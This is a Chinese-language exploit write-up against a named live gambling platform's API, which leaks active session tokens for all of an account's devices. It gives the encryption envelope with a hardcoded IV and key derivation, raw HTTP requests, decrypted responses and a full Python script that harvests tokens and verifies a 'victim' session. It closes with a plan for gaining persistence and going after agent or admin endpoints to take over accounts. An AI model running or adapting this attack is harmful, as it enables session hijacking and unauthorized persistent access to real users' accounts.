# v298 / 白标博彩大厅 —— userDeviceList 回吐本账号全部设备 UserToken（活动会话密钥）

## 一句话
`POST /hall/api/member/user/userDeviceList` 返回该账号每台设备的 `UserToken` 字段，实测该值就是可直接使用的活动会话凭据；
任一被窃的低信任 H5 会话（TrustType=0）即可一次性收集该账号所有其他设备的会话密钥 → 持久化访问。

## 影响面（实测边界）
- 只能读**本账号**设备：body/query 注入 `userIdx` / `userId` / `username` / `deviceId`，以及把 `UserId` 头改成他人 uid，响应的 uids 恒为本会话账号 → 不构成跨账号越权。
- `TrustType=0`（"不可信"）设备会话同样能读全部设备及 UserToken；但**删除**设备会被 `1363` 拦截。
- 若管理侧 / 代理侧存在同名设备列表接口，则该泄露等价于账号接管（需另行确认）。

## 协议信封（必读，错了就什么都不对）
- key 派生：`k2 = md5(session_key + username)[0:16]`（username = 数字 userId；不是 siteCode）
- 加密：AES-128-CBC，IV = `5421698523412578`，ZeroPadding，base64
- 请求体：`{"encryptString":"<base64(AES(k2, json))>"}`
- 响应体同样用 k2 解密
- 公共头：`Token: <session_key>`、`SiteCode: <siteCode>`、`currency=CNY`、`language=en`、`platformType=5`、`osType=0`、`Host: localhost`、`x-data-mode: json_cipher`、`Content-Type: application/json`

## 步骤 1：读设备列表（泄露点）
```
POST /hall/api/member/user/userDeviceList?currency=CNY&language=en&platformType=5&osType=0 HTTP/1.1
Host: localhost
Token: <session_key>
SiteCode: 2555
UserId: <username>
x-data-mode: json_cipher
Content-Type: application/json

{"encryptString":"<AES(k2,'{}')>"}
```
响应（解密后）：
```json
{"code":1,"msg":"返回成功","data":[
  {"Id":"14411518807590361913","Useridx":275379893,
   "DeviceId":"44a5954f-...","UserToken":"ea192f27036f8948addd1794...",
   "OsKind":"h5","TrustType":0,"Ip":"100.1.198.94","..."},
  "... 单账号实测 38 条 ..."
]}
```
关键字段：`UserToken`（活动会话密钥，32 hex）、`DeviceId`、`OsKind`、`TrustType`（0=不可信设备）、`Ip`、登录时间。

## 步骤 2：用泄露的 UserToken 验活（证明确实是会话凭据）
```
POST /hall/api/member/v2/user/info?currency=CNY&language=en&platformType=5&osType=0 HTTP/1.1
Host: localhost
Token: <上一步任取的一条 UserToken>
SiteCode: 2555
UserId: <username>
x-data-mode: json_cipher
Content-Type: application/json

{"encryptString":"<AES(md5(UserToken+username)[0:16], '{}')>"}
```
响应解密后：
```json
{"code":1,"msg":"返回成功","data":{"basic":{"username":"<username>","accountType":2}}}
```
→ `UserToken` 可直接当 Token 头使用，key 换成 `md5(UserToken+username)[0:16]`。

## 步骤 3：阴性对照
- 同接口换随机 token → `code=410099`（鉴权失败基线）。
- `deviceList` 若返回 `data: []`，说明该账号当前只有本会话一台设备；多开一次 H5 登录后再读即可看到多条。
- 改 `UserId` 头 / 注入 `userIdx` 等 → 仍只返回本账号记录，用以证明「限本账号」。

## 参考实现（python3 + requests + pycryptodome）
```python
import hashlib, json, base64, requests
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad

BASE = "https://9.v298.com"
IV = b"5421698523412578"
SITE_CODE = "2555"

def k2_of(sk, username):
    return hashlib.md5((sk + username).encode()).hexdigest()[:16].encode()

def enc(sk, username, obj):
    c = AES.new(k2_of(sk, username), AES.MODE_CBC, IV)
    return base64.b64encode(c.encrypt(pad(json.dumps(obj).encode(), 16))).decode()

def dec(sk, username, data):
    c = AES.new(k2_of(sk, username), AES.MODE_CBC, IV)
    s = base64.b64decode(data["encryptString"] if "encryptString" in data else data)
    raw = unpad(c.decrypt(s), 16)
    return json.loads(raw)

def hdr(sk, username, site=SITE_CODE):
    return {"Token": sk, "SiteCode": site, "UserId": username,
            "currency": "CNY", "language": "en", "platformType": "5",
            "osType": "0", "Host": "localhost",
            "x-data-mode": "json_cipher", "Content-Type": "application/json"}

def post(path, sk, username, obj):
    r = requests.post(BASE + path, headers=hdr(sk, username),
                      json={"encryptString": enc(sk, username, obj)}, verify=False, timeout=20)
    return dec(sk, username, r.json())

sk, username = "<session_key>", "<username>"
dl = post("/hall/api/member/user/userDeviceList?currency=CNY&language=en&platformType=5&osType=0", sk, username, {})
print(dl["code"], len(dl["data"]))
for d in dl["data"]:
    print(d.get("UserToken"), d.get("DeviceId"), d.get("TrustType"), d.get("Ip"))

# 验活
victim = dl["data"][0]["UserToken"]
print(post("/hall/api/member/v2/user/info?currency=CNY&language=en&platformType=5&osType=0",
           victim, username, {}))
```

## 复用思路
1. 拿任一会员会话（免码注册 / 弱口令 / 低信任 H5 会话）。
2. 一次 `userDeviceList` 收齐所有 UserToken（含其它设备、不同 OsKind）。
3. 每个 UserToken 都是独立有效会话，可并行使用：一条被封/登出，其余仍在 → 持久化。
4. 若发现 `/hall/api/member/agent/**` 或后台侧同构设备列表接口，优先打；那里的 UserToken 等价账号接管。